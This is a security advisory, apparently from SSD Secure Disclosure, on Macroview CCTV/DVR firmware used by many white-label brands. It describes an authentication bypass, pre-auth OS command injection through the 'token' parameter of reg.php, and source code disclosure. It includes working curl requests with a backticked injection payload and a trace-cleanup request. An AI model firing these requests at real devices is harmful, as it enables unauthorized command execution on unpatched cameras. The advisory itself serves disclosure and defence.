# ssd-macroview-pre-auth-rce-2026-12-17

- **Source URL:** https://ssd-disclosure.com/macroview-pre-auth-rce/
- **Fetched:** 2026-12-18
- **Researcher:** 0xacb
- **Method:** curl + trafilatura readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---

##### Summary

[Macroview](http://macrocctv.com/) is a Korean company that specializes in CCTV technology. It doesn’t seem to be a direct-to-consumer seller, but rather a company which sells its products to various other companies as as whitelabel product.

Here are some of the companies which (in my assessment) use Macroview as their base product.

- Vitek
- Thrive
- Wisecon
- Sanyo
- Inodic
- CBC
- Elbex
- Y3K
- KTNC
- IVSION
- HDPLUS
- SPERADO
- CCTV\_STAR
- ACE
- QOC
- DODWELL
- ELMO
- MMNET

The device has several vulnerabilities, an authentication bypass, and a post authentication RCE – when combined they allow you run arbitrary commands without authentication.

##### **Vendor Response**

We never received any response from the vendor regarding our report.

##### Credit

An independent security researcher reported this vulnerability to SSD Secure Disclosure.

##### Affected Versions

- All the three vulnerabilities affect versions from 2017 to date (up-to 2021 at least)
- release\_date.2017-04-05, release\_date.2018-09, release\_date.2019-02-14, release\_date.2020-05-18, release\_date.2021-03-09 are confirmed to be vulnerable.

##### Authentication Bypass

Authentication is done by including `loign_timeout.php`. PHP scripts which include the following code snippet are assumed to be authenticated.

\<?
session\_start();
include "../login\_timeout.php";
?>

Lets look at login\_timeout.php

```
<?
$t = time() - $_SESSION["session_time"];
if ($t < 0 || $t > (5*60))	// 5 * 60
{
	if ($_SESSION["session_id"] == "ss_admin")
	{
		$r_str = "";
		$socket = socket_create(AF_INET, SOCK_STREAM, SOL_TCP);
		if (socket_connect ( $socket , "127.0.0.1", 1000))
		{
			socket_write( $socket, "adm2");
			socket_write( $socket, "\n");
			$r_str = socket_read( $socket , 4, PHP_NORMAL_READ);
			socket_close( $socket);
		}	
	}
	
	session_destroy();	
	$_SESSION["session_id"] = "";
	printf( "<script>top.location.href=\"/index.html\"</script>");
	
}
else
{
	$_SESSION["session_time"] = time();
	if ($_SESSION["session_id"] == "ss_admin")
	{
		$r_str = "";
		$socket = socket_create(AF_INET, SOCK_STREAM, SOL_TCP);
		if (socket_connect ( $socket , "127.0.0.1", 1000))
		{
			socket_write( $socket, "adm1");
			socket_write( $socket, "\n");
			$r_str = socket_read( $socket , 4, PHP_NORMAL_READ);
			socket_close( $socket);
			
			///printf( "%s<br>", $r_str);
			
			if ($r_str == "tout")
			{
				session_destroy();
				$_SESSION["session_id"] = "";
				///printf( "TIME OUT\n");
				printf( "<script>top.location.href=\"/index.html\"</script>");
				///session_destroy();	
				///$_SESSION["session_id"] = "";
			}
			else if ($r_str == "adm3")
			{
				session_destroy();
				$_SESSION["session_id"] = "";
				//		
				printf( "<script>alert( \"DVR in Menu Mode\"); top.location.href=\"/index.html\"</script>");
			}
				
		}	
	}
}
?>
```
It will calculate the difference between current time and `$_SESSION["session_time"]`, and if it’s below zero or above five minutes, it will destroy the PHP session by calling `session_destroy()` and setting `$_SESSION["session_id"]` to an empty string.

Additionally, if the logged in user is admin (`"session_id"] == "ss_admin"`), it will connect to port 9000 on localhost and send `adm2\n` to the socket.

Finally, it will redirect the browser to index.html by setting `top.location` to index.html.

If the calculated time difference is under 5 minutes, it will update `$_SESSION["session_time"]` to current time, and if the logged in user is admin, it will send `adm1\n` to localhost:9000, call `session_destroy()`, set `$_SESSION["session_id"]` to an empty string, and finally redirect the browser to index.html.

The problem is, one PHP pages called with this file included in the beginning, a session will be created and destroyed, but nothing else will happen. The rest of the PHP script will be executed anyways.

It will only redirect to `index.html` when requested in a browser. Using other tools such as curl of BurpSuite repeater will bypass the redirect and execute the called PHP script.

##### RCE (Pre-authenticated with Vulnerabilty #1)

The vulnerable script is `htdocs/dropbox/reg.php`. The script is assumed by the developers to be access post-authentication, but since we have an authentication bypass, it essentially becomes a pre-auth script.

```
<?
session_start();
include "../login_timeout.php";
?>
...
<SCRIPT type="text/javascript">
function on_load()
{
<?
$token = $_POST["token"];
if ($token != "")
{
	system( "chmod 777 /aux/access_token");
	system( sprintf( "echo %s > /aux/access_token", $token));
	system( "chmod 777 /aux/access_token");
}
  
$token = exec( "cat /aux/access_token");
printf( 'document.getElementById("token").value = "%s"', $token);
?>
}
...
<body onload=on_load()>
```
The vulnerable code is `system( sprintf( "echo %s > /aux/access_token", $token))`, where `token` is taken form POST data and injected into a `system` command resulting in a classic OS command injection.

The output of the result is also rendered in the response

```
$token = exec( "cat /aux/access_token");
printf( 'document.getElementById("token").value = "%s"', $token);
```
This makes it even more easier to observe the result of our injection.

It’s also easy to clean up the artifact of the attack. We just need to send an empty value as `token`, and it will overwrite the result file `/aux/access_token`, removing the trace.

Here is a request exploiting the vulnerability

```
$ curl -vk 'http://target:port/cgi-bin/php/htdocs/dropbox/reg.php' -d 'token=`ls /`'
...
<SCRIPT type="text/javascript">
function on_load()
{
	document.getElementById("token").value = "aux aux2 bin boot dev dev_tmp etc etc_tmp hisi-pci hitoe home init lib linuxrc mkimg.rootfs mknod_console mnt nfsroot opt proc root sbin share sys tmp usr var var_tmp work"	
}
...
```
Here is the cleanup request

```
$ curl -vk 'http://target:port/cgi-bin/php/htdocs/dropbox/reg.php' -d 'token=""'
...
function on_load()
{
	document.getElementById("token").value = ""	
}
```
##### Source code disclosure

This is a type of information leak vulnerability introduced into the product because of mis-configuration of the web server.

To understand this vulnerability fully, we have to go to how the server is serving static requests and executing PHP files and CGI binaries.

The main binary handling a lot of operations in the DVR is `h4`. It’s also responsible for setting up the web server environment and starting it.

It’s a large C++ binary (\~14Mb) with out symbols.

After loading it into IDA and doing some string analysis and decompilation to understand how it works, we can see that `sub_3A8F8` is responsible for setting up and starting the web server.

```
FILE *__fastcall sub_3A8F8(int a1, int a2)
{
...
  system("ln -s /work /opt/www/viewer");
  printf("RunWebServer11 : %d, %d\n", v7, v6);
  printf("RunWebServer22 : %d, %d\n", dword_D8A158, dword_D8A15C);
  ...
```
It will check whether the webserver is Boa or Lighthttpd, and will setup directories and configurations.

 ```
strcpy(document_root, "/opt/www");
 ...
 stream = fopen("/work/boa.conf", "wt");
if ( stream )
{
  fprintf(stream, "Port %d\n", v7);
  fwrite("Group nogroup\n", 1u, 0xEu, stream);
  fprintf(stream, "DocumentRoot %s\n", document_root);
  fwrite("UserDir public_html\n", 1u, 0x14u, stream);
  fwrite("DirectoryIndex index.html\n", 1u, 0x1Au, stream);
  fwrite("DirectoryMaker /usr/lib/boa/boa_indexer\n", 1u, 0x28u, stream);
  fwrite("KeepAliveMax 1000\n", 1u, 0x12u, stream);
  fwrite("KeepAliveTimeout 10\n", 1u, 0x14u, stream);
  fwrite("MimeTypes /dev/null\n", 1u, 0x14u, stream);
  fwrite("DefaultType text/html\n", 1u, 0x16u, stream);
  fwrite("CGIPath /bin:/usr/bin:/usr/local/bin\n", 1u, 0x25u, stream);
  fwrite("Alias /webviewer /work\n", 1u, 0x17u, stream);
  fwrite("Alias /doc /usr/doc\n", 1u, 0x14u, stream);
  fwrite("Alias /img /work/img\n", 1u, 0x15u, stream);
  fwrite("Alias /bmp /jffs2/bmp\n", 1u, 0x16u, stream);
  fprintf(stream, "ScriptAlias /cgi-bin/ %s/cgi-bin/\n", document_root);
  fwrite("SinglePostLimit 100000000\n", 1u, 0x1Au, stream);
  fclose(stream);
```
The important line here is where it sets the alias for `cgi-bin`.

`ScriptAlias` will enable execution of scripts in the document root ([https://www.systutorials.com/docs/linux/man/8-boa/](https://www.systutorials.com/docs/linux/man/8-boa/))

fprintf(stream, "ScriptAlias /cgi-bin/ %s/cgi-bin/\n", document\_root);

Therefore, a request to `/cgi-bin/` will be translated to `/opt/www/cgi-bin/`

It will then create a symbolic link to the CGI directory and start the server

sprintf(s, "mkdir /work/cgi-bin; ln -s %s /work/cgi-bin/php", document\_root);
system(s);
...
sprintf(command, "export TMP=/work/tmp; %s", "./boa -c /work > /dev/null &");
system(command);

Here `/opt/www` is symlinked to `/work/cgi-bin/php`.

Then, most importantly, boa is started with the server-root of `work` (-c option).

Here, a confusion will arise when requesting a resource. If a request to a a CGI file (script or binary) it will be translated by the `ScriptAlias` Directive, and then symbolic link following, and finally execution. Here is an example.

$ curl -vk 'http://target:port/cgi-bin/php/htdocs/dropbox/reg.php'
/work/cgi-bin/php/htdocs/dropbox/reg.php --> /opt/www/cgi-bin/php/htdocs/dropbox/reg.php (ServerRoot resource access: symlink to document root)
/cgi-bin/php/htdocs/dropbox/reg.php --> /opt/www/cgi-bin/php/htdocs/dropbox/reg.php (ScriptAlias directive and will be treated as a CGI file)
PHP file will be executed
HTTP/1.0 200 OK
Date: Fri, 29 Dec 2023 14:21:30 GMT
Server: Boa/0.94.13
Connection: close
X-Powered-By: PHP/7.0.22
Set-Cookie: PHPSESSID=68c258e7c062d01123540a7187f4f89b; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Content-type: text/html; charset=UTF-8
\<script>top.location.href="/index.html"\</script>
\<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-transitional.dtd">
\<html xmlns="http://www.w3.org/1999/xhtml">
\<head>
\<meta http-equiv="Content-Type" content="text/html; charset=utf-8" />
\<title>DROPBOX\</title>
...

But what would happen if a request to a file is made with out the `/cgi-bin/` prefix?

Since the server-root is `/work`, the request will be symlink followed to `/opt/www/requested/path`. But since the `/cgi-bin` is not there, the `ScriptAlias` directive will not be active in this case and the file will not be treated as a CGI file, but rather a static file, as in an image or an HTML page.

This will result in PHP scripts to be fetched without being interpreted, resulting in source code reveal.

And according to [boa documentation](http://www.boa.org/0.92/details.html), there are no access control features, and symbolic links are followed to read any file it can read.

Here is an example request to exploit the vulnerability.

$ curl -vk 'http://target:port/htdocs/dropbox/reg.php'
/work/htdocs/dropbox/reg.php --> /opt/www/htdocs/dropbox/reg.php (ServerRoot resource access: symlink to document root and the file is found)
But no cgi-bin aliasing done, the file is treated as a static file and returned in its entirity. 
HTTP/1.0 200 OK
Date: Fri, 29 Dec 2023 14:33:46 GMT
Server: Boa/0.94.13
Connection: close
Content-Length: 2647
Last-Modified: Thu, 14 Feb 2019 03:35:36 GMT
Content-Type: text/html
\<?
session\_start();
include "../login\_timeout.php";
?>
...

This will allow us to check for whether vulnerable PHP scripts exist in target devices, and whether the vendor modified/patched the files when modifying the product.
